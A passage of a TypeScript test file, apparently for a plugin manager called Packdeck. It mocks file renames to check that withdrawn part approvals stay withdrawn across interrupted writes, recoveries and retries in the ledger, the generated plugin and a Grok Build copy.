    assertOnlyFalls(watch.each[id]!, ["ledger", "generated", "grok"], withdrawnAt);
    if (edit) {
      assert.throws(() => again.plugins.undo(second.id), /changed|outside|no longer|could not|refus/);
      assert.equal(fs.readFileSync(added, "utf8"), "mine\n", "the added file is still there");
    } else assert.equal(again.plugins.undo(second.id).id, second.id);
  });
}

// Intent: Restore takes back every yes while a recovery is pending, and the recovery that follows never makes a part reachable.
test("each output separately never rises after a withdrawal: Restore with a recovery pending, then a retry", (t) => {
  const { homes, engine, plugin, id, pending, block } = interruptedApply(t, (homes, engine) => {
    fs.mkdirSync(homes.grok, { recursive: true });
    engine.off("Work");
    engine.on("Work");
  });
  const watch = observer(homes, plugin, [id]);
  watch.sample();
  const renameDuring = fs.renameSync;
  const during = t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    (renameDuring as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
    watch.sample();
  });
  engine.restore();
  watch.sample();
  during.mock.restore();
  // The Restore boundary: it takes every yes back, so the ledger no longer holds the part before the recovery that follows runs.
  assert.equal(watch.series.ledger.at(-1), false, "Restore took the yes back");
  block.retire = false;
  block.history = false;
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    (rename as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
    watch.sample();
  });
  engine.createProfile("Other");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false, "the recovery finished");
  assertOnlyFalls(watch.series, ["ledger", "generated", "grok"]);
});

// Intent: two denials of yeses found only in the interrupted set's saved ledger are both kept, and a retry restores neither.
test("two Parts denials of yeses held only by an interrupted set are both honoured on retry", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const parts = engine.parts() as (Part & { id: string; hash: string })[];
  const second = parts.find((part) => part.label === "tool server docs")!;
  engine.allowPart(second.id, second.hash);
  const first = notes();
  engine.allowPart(first.id, first.hash);
  // Both yeses reach the generated plugin and the owned Grok Build copy before the interrupted set, so each starts in all three.
  fs.mkdirSync(homes.grok, { recursive: true });
  engine.off("Work");
  engine.on("Work");
  const watch = observer(homes, plugin, [first.id, second.id], { [first.id]: "notes", [second.id]: "docs" });
  watch.sample();
  const ledger = path.join(homes.packdeck, "approvals.json");
  const rename = fs.renameSync;
  const block = { ledger: true, any: false };
  // Every journal save is read as it is made, so the ids owed together are seen before any recovery step that follows.
  const saves: string[][] = [];
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (String(to) === path.join(homes.packdeck, ".plugin-write.json")) {
      const saved = JSON.parse(fs.readFileSync(String(from), "utf8"));
      saves.push([saved.revoked?.ids, ...saved.steps.map((step: { withdrawn?: string[] }) => step.withdrawn)].flat().filter(Boolean));
    }
    if (block.any && String(to) === ledger) throw new Error("could not write approvals.json");
    if (block.ledger && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    const result = rename(from, to);
    watch.sample();
    return result;
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  engine.denyPart(first.id);
  const held = JSON.parse(fs.readFileSync(path.join(homes.packdeck, ".plugin-write.json"), "utf8"));
  assert.deepEqual([held.revoked?.ids, ...held.steps.map((step: { withdrawn?: string[] }) => step.withdrawn)].flat().filter(Boolean), [first.id], "the first withdrawal is owed while the record is held");
  // The ledger can no longer be written, so recovery stays pending while the second withdrawal is recorded beside the first.
  block.any = true;
  try { engine.denyPart(second.id); } catch { /* the approvals list could not be written; the withdrawal is still recorded */ }
  block.any = false;
  assert.ok(saves.some((owed) => owed.includes(first.id) && owed.includes(second.id)), `one journal save owes both withdrawals: ${JSON.stringify(saves)}`);
  block.ledger = false;
  watch.sample();
  const again = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner: { run: () => success } });
  again.createProfile("Other");
  watch.sample();
  t.mock.restoreAll();
  assert.equal(fs.existsSync(path.join(homes.packdeck, ".plugin-write.json")), false);
  // Each yes falls in the ledger, the generated plugin and the owned Grok Build copy separately, and the retry rebuilt the copy.
  assertEachFalls(watch);
  assertRebuiltGrokCopy(watch, plugin);
});

// Intent: a ledger Packdeck cannot verify is never rewritten by recovery; its exact bytes and the owed withdrawal stay, and the
// refusal publishes nothing: the generated plugin and the owned Grok Build copy keep their bytes and never gain the part.
test("a recovery leaves an unverifiable approval list byte for byte and keeps the withdrawal owed", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  fs.mkdirSync(homes.grok, { recursive: true });
  engine.off("Work");
  engine.on("Work");
  const watch = observer(homes, plugin, [id], { [id]: "notes" });
  watch.sample();
  const ledger = path.join(homes.packdeck, "approvals.json");
  const rename = fs.renameSync;
  const block = { ledger: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (block.ledger && String(to) === ledger && path.basename(String(from)).startsWith(".plugin-backup-")) throw new Error("could not put back approvals.json");
    const result = rename(from, to);
    watch.sample();
    return result;
  });
  assert.throws(() => withPluginWrites(homes.packdeck, () => {
    const empty = path.join(homes.packdeck, "next-ledger.json");
    fs.writeFileSync(empty, JSON.stringify({ version: 1, approvals: [] }, null, 2) + "\n");
    replacePluginPath(ledger, empty, { expected: writeDigest(ledger) });
    throw new Error("a later step failed");
  }), /recovery|could not put back/);
  const damaged = '{"version":1,"approvals":[{"id":7}]}\n';
  fs.writeFileSync(ledger, damaged);
  const outputs = () => [writeDigest(plugin), writeDigest(watch.folder)];
  const before = outputs();
  watch.sample();
  block.ledger = false;
  try { engine.denyPart(id); } catch { /* the damaged list refuses to be changed; the withdrawal is still recorded */ }
  watch.sample();
  assert.throws(() => engine.createProfile("Other"), /cannot be read as a list of yeses/, "recovery reached the ledger check and refused there");
  watch.sample();
  t.mock.restoreAll();
  assert.equal(fs.readFileSync(ledger, "utf8"), damaged, "the unverifiable list is untouched");
  assert.deepEqual(outputs(), before, "the generated plugin and the Grok Build copy are as they were");
  // Judged over every sample taken since the part was approved, so the refusal's own boundary cannot be dropped from the tail.
  assertNeverRises(watch.each[id]!, ["ledger", "generated", "grok"]);
  const record = JSON.parse(fs.readFileSync(path.join(homes.packdeck, ".plugin-write.json"), "utf8"));
  const owed = [record.revoked?.ids, ...record.steps.map((step: { withdrawn?: string[] }) => step.withdrawn)].flat().filter(Boolean);
  assert.deepEqual([...new Set(owed)], [id], "the withdrawal of exactly this yes stays owed");
});

// Intent: a denial of an id no ledger holds withdraws nothing ("leave an unknown ID untouched"): through the real engine the
// journal, the ledger, the generated plugin and the owned Grok Build copy keep their bytes, and the interrupted Apply the record
// belongs to still rolls back on retry, which is what tells that no-op apart from a completed withdrawal.
test("denying an unknown id through the engine changes none of the ledger, the generated plugin, the Grok Build copy or the journal", (t) => {
  const { homes, engine, plugin, id, pending, block } = interruptedApply(t, (homes, engine) => {
    fs.mkdirSync(homes.grok, { recursive: true });
    engine.off("Work");
    engine.on("Work");
  });
  const ledger = path.join(homes.packdeck, "approvals.json");
  const watch = observer(homes, plugin, [id], { [id]: "notes" });
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    const result = rename(from, to);
    watch.sample();
    return result;
  });
  watch.sample();
  const state = () => [fs.readFileSync(pending, "utf8"), fs.readFileSync(ledger, "utf8"), writeDigest(plugin), writeDigest(watch.folder)];
  const before = state();
  assert.throws(() => engine.denyPart("notes-that-no-ledger-holds"), /not|unknown|no yes|nothing/i);
  assert.deepEqual(state(), before, "journal, ledger, generated plugin and Grok copy are untouched");
  block.retire = false;
  block.history = false;
  engine.createProfile("Other");
  watch.sample();
  t.mock.restoreAll();
  // A completed retry rolls the refused set back with the yes still on record, so the part is reachable again in every output.
  assert.equal(fs.existsSync(pending), false, "the retry cleared the record");
  assert.equal(watch.each[id]!.ledger.at(-1), true, "the yes is still in the ledger");
  assert.equal(watch.each[id]!.generated.at(-1), true, "and in the generated plugin");
  assert.equal(watch.each[id]!.grok.at(-1), true, "and in the Grok Build copy");
});
